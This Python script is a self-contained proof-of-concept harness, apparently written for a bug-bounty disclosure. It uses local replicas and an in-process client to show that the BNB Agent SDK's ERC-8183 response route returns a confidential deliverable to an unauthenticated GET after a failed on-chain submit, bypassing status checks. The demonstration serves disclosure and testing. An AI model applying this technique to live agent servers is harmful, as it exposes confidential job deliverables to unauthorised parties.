#!/usr/bin/env python3
"""
Source-derived regression harness for BNB Agent SDK pre-submit disclosure.

Upstream revision: bnb-chain/bnbagent-sdk main
Commit: 9ccb752beeaabe699810aac748e028dac965d247

This is an isolated harness, NOT an import of the full upstream package.
It mirrors the relevant ordering in:
  python/bnbagent/erc8183/job_ops.py:
    submit_result(): upload -> _deliverable_urls[job_id] assignment -> submit()
    _get_response_uncached(): cached URL -> local file -> get_job/status check
  python/bnbagent/storage/local_storage_provider.py:
    upload(filename="erc8183-job-{id}.json")
  python/examples/agent-server/src/erc8183_server.py:
    unauthenticated GET response route -> job_ops.get_response()

Dependencies: fastapi, httpx
Run: python bug-bounty/pocs/bnbagent-erc8183-pre-submit-disclosure.py
"""

import asyncio
import json
import tempfile
from pathlib import Path

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
from httpx import ASGITransport, AsyncClient


class LocalStorageProviderReplica:
    """Relevant filename/write/read semantics of LocalStorageProvider."""
    uses_file_url = True

    def __init__(self, base_dir: str):
        self._base = Path(base_dir)
        self._base.mkdir(parents=True, exist_ok=True)

    async def upload(self, data: dict, filename: str | None = None) -> str:
        fname = filename if filename.endswith(".json") else f"{filename}.json"
        filepath = self._base / fname
        filepath.write_text(
            json.dumps(data, sort_keys=True, separators=(",", ":")),
            encoding="utf-8",
        )
        return f"file://{filepath.resolve()}"

    async def download(self, url: str) -> dict:
        path = url[7:] if url.startswith("file://") else url
        return json.loads(Path(path).read_text(encoding="utf-8"))


class FakeCommerce:
    def __init__(self):
        self.w3 = type("W3", (), {"eth": type("Eth", (), {"chain_id": 97})()})()
        self.address = "0x" + "33" * 20


class FakeERC8183:
    def __init__(self):
        self.commerce = FakeCommerce()
        self.router = type("Router", (), {"address": "0x" + "44" * 20})()
        self.policy = type("Policy", (), {"address": "0x" + "55" * 20})()

    def submit(self, job_id, deliverable, opt_params):
        raise RuntimeError("SubmissionTooLate: deadline elapsed after upload")


class ManifestReplica:
    def __init__(self, job_id, chain_id, contracts, response, metadata):
        self.job_id = job_id
        self.chain_id = chain_id
        self.contracts = contracts
        self.response = response
        self.metadata = metadata

    def to_dict(self):
        return {
            "version": "1",
            "job": {"id": self.job_id, "chain_id": self.chain_id},
            "contracts": self.contracts,
            "response": self.response,
            "metadata": self.metadata,
        }

    def manifest_hash(self):
        return bytes([0x11]) * 32


class SourceDerivedJobOps:
    """Minimal source-derived implementation of the relevant ordering."""

    def __init__(self, storage):
        self._storage = storage
        self._deliverable_urls = {}
        self._client = FakeERC8183()
        self._agent_url = "https://agent.example/erc8183"
        self.agent_address = "0x" + "11" * 20
        self.chain_status = "FUNDED"
        self.status_reads = 0
        self._response_tasks = {}

    async def verify_job(self, job_id):
        # Synthetic successful pre-upload verification.
        return {"valid": True, "job": {"jobId": job_id}}

    def _public_deliverable_url(self, job_id, storage_url):
        if storage_url and not storage_url.startswith("file://"):
            return storage_url
        return f"{self._agent_url.rstrip('/')}/job/{job_id}/response"

    async def submit_result(self, job_id, response_content, metadata=None):
        # Mirrors job_ops.py submit_result manifest construction and critical order.
        verification = await self.verify_job(job_id)
        if not verification.get("valid"):
            return {"success": False, "error": "verification failed"}

        manifest = ManifestReplica(
            job_id=job_id,
            chain_id=97,
            contracts={
                "commerce": self._client.commerce.address,
                "router": self._client.router.address,
                "policy": self._client.policy.address,
            },
            response={"content": response_content, "content_type": "text/plain"},
            metadata=metadata or {},
        )
        data = manifest.to_dict()
        deliverable = manifest.manifest_hash()

        # Critical upstream order: persist/cache URL before on-chain submit.
        storage_url = await self._storage.upload(data, f"erc8183-job-{job_id}.json")
        self._deliverable_urls[job_id] = storage_url
        public_url = self._public_deliverable_url(job_id, storage_url)

        try:
            await asyncio.to_thread(
                self._client.submit,
                job_id,
                deliverable,
                {"deliverable_url": public_url},
            )
            return {"success": True}
        except Exception as exc:
            # Upstream catches the submit error but does not clear the URL/file.
            return {"success": False, "error": str(exc)}

    async def get_job(self, job_id):
        self.status_reads += 1
        return {
            "success": True,
            "provider": self.agent_address,
            "status": self.chain_status,
        }

    async def _get_response_uncached(self, job_id):
        # Mirrors upstream branch ordering exactly: cache -> local file -> status.
        url = self._deliverable_urls.get(job_id)
        if url:
            try:
                data = await self._storage.download(url)
                return {"success": True, **data}
            except Exception:
                pass

        if hasattr(self._storage, "_base"):
            try:
                filepath = self._storage._base / f"erc8183-job-{job_id}.json"
                if filepath.exists():
                    data = json.loads(filepath.read_text(encoding="utf-8"))
                    return {"success": True, **data}
            except Exception:
                pass

        status_result = await self.get_job(job_id)
        if not status_result.get("success"):
            return {"success": False, "error_code": "chain_unavailable", "retryable": True}
        if str(status_result.get("provider", "")).lower() != self.agent_address.lower():
            return {"success": False, "error_code": "not_found"}
        if status_result.get("status") in ("OPEN", "FUNDED"):
            return {"success": False, "error_code": "not_found"}
        return {"success": False, "error_code": "not_found"}

    async def get_response(self, job_id):
        task = self._response_tasks.get(job_id)
        if task is None:
            async def resolve():
                try:
                    return await self._get_response_uncached(job_id)
                finally:
                    self._response_tasks.pop(job_id, None)
            task = asyncio.create_task(resolve())
            self._response_tasks[job_id] = task
        return dict(await asyncio.shield(task))


async def main():
    with tempfile.TemporaryDirectory() as td:
        storage = LocalStorageProviderReplica(td)
        ops = SourceDerivedJobOps(storage)

        submit = await ops.submit_result(
            42, "CONFIDENTIAL-DELIVERABLE", {"model": "synthetic"}
        )
        assert submit["success"] is False
        assert "SubmissionTooLate" in submit["error"]
        assert ops.chain_status == "FUNDED"
        assert (Path(td) / "erc8183-job-42.json").exists()

        app = FastAPI()
        app.state.ops = ops

        @app.get("/erc8183/job/{job_id}/response")
        async def get_job_response(job_id: int, request: Request):
            # Upstream additionally applies per-IP/global rate limits.
            # Those limits throttle requests but do not authenticate callers.
            result = await app.state.ops.get_response(job_id)
            if not result.get("success"):
                return JSONResponse(result, status_code=404)
            return JSONResponse(result)

        async with AsyncClient(
            transport=ASGITransport(app=app), base_url="http://local"
        ) as client:
            response = await client.get("/erc8183/job/42/response")

        assert response.status_code == 200
        assert response.json()["response"]["content"] == "CONFIDENTIAL-DELIVERABLE"
        assert ops.status_reads == 0
        print("PASS: upload succeeded; on-chain submit failed with SubmissionTooLate.")
        print("PASS: job remained FUNDED.")
        print("PASS: unauthenticated GET returned the confidential deliverable (HTTP 200).")
        print("PASS: on-chain status/provider checks were bypassed (status_reads=0).")
        print("ARTIFACT: erc8183-job-42.json remained after failed submission.")

    # Negative control: no uploaded URL/file -> status check rejects FUNDED job.
    with tempfile.TemporaryDirectory() as td:
        clean = SourceDerivedJobOps(LocalStorageProviderReplica(td))
        result = await clean.get_response(42)
        assert result == {"success": False, "error_code": "not_found"}
        assert clean.status_reads == 1
        print("PASS: negative control without stored deliverable returns not_found.")


if __name__ == "__main__":
    asyncio.run(main())
